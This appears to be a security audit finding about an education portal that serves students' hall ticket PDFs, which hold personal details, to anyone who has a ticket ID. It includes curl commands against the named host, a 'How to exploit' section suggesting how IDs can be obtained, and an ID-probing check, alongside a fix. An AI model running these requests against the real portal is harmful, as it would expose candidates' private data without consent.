# F9 - Unauthenticated Hall Ticket PDF

**Severity:** HIGH
**Status (Dec 2026):** EXISTS
**Untouched since October 2026**

## What it is

`GET /hallticket/<id>/` returns a candidate's hall ticket PDF with no authentication at all:
- No session cookie
- No Authorization header
- No CSRF token
- No rate limit

The only protection is the hall ticket ID in the URL, which has good entropy (8 mutations → 404).

## Proof

```bash
curl https://beta.nptel.ac.in/hallticket/HT-XXXX-XXXX-XXXX/
→ 200 application/pdf 755,739 bytes
```

## Data in the PDF

- **Name:** <redacted>
- **DOB:** <redacted-dob>
- **NOC Registration:** NOC<redacted>
- **Course:** CS163 Introduction to Algorithms and Analysis
- **Exam Date:** Friday, 23 October 2026
- **Exam Centre:** CORE TECHNOLOGIES
- **Venue Address:** <redacted>, <redacted>, NH-16, Service Road,
  Near <redacted>, <redacted>, <redacted>, Andhra Pradesh, India, <pin>

## How to exploit

```bash
# Just GET the hall ticket URL - that's it
curl -O https://beta.nptel.ac.in/hallticket/HT-XXXX-XXXX-XXXX/
```

If you have a hall ticket ID (obtained from: a candidate sharing their ticket,
F2b data extraction, college publications, etc.), you can download the full
hall ticket PDF.

Hall ticket IDs from the original audit are still valid.

## IDOR check

```bash
# Valid ID → 200, 755KB
curl -s -o /dev/null -w "%{size_download}" https://beta.nptel.ac.in/hallticket/HT-XXXX-XXXX-XXXX/
# → 755739

# Invalid IDs → 9 bytes (error page)
curl -s -o /dev/null -w "%{size_download}" https://beta.nptel.ac.in/hallticket/HT-AAAA-BBBB-CCCC/
# → 9
```

## Fix

Require the same session check the rest of the portal uses - serve the PDF only when
the session's email matches the ticket's owner.

## Why it wasn't fixed

F2 was the headline vulnerability. F9 is a separate, independent bug that doesn't
depend on auth at all. It was likely overlooked in the rush to fix the critical finding.
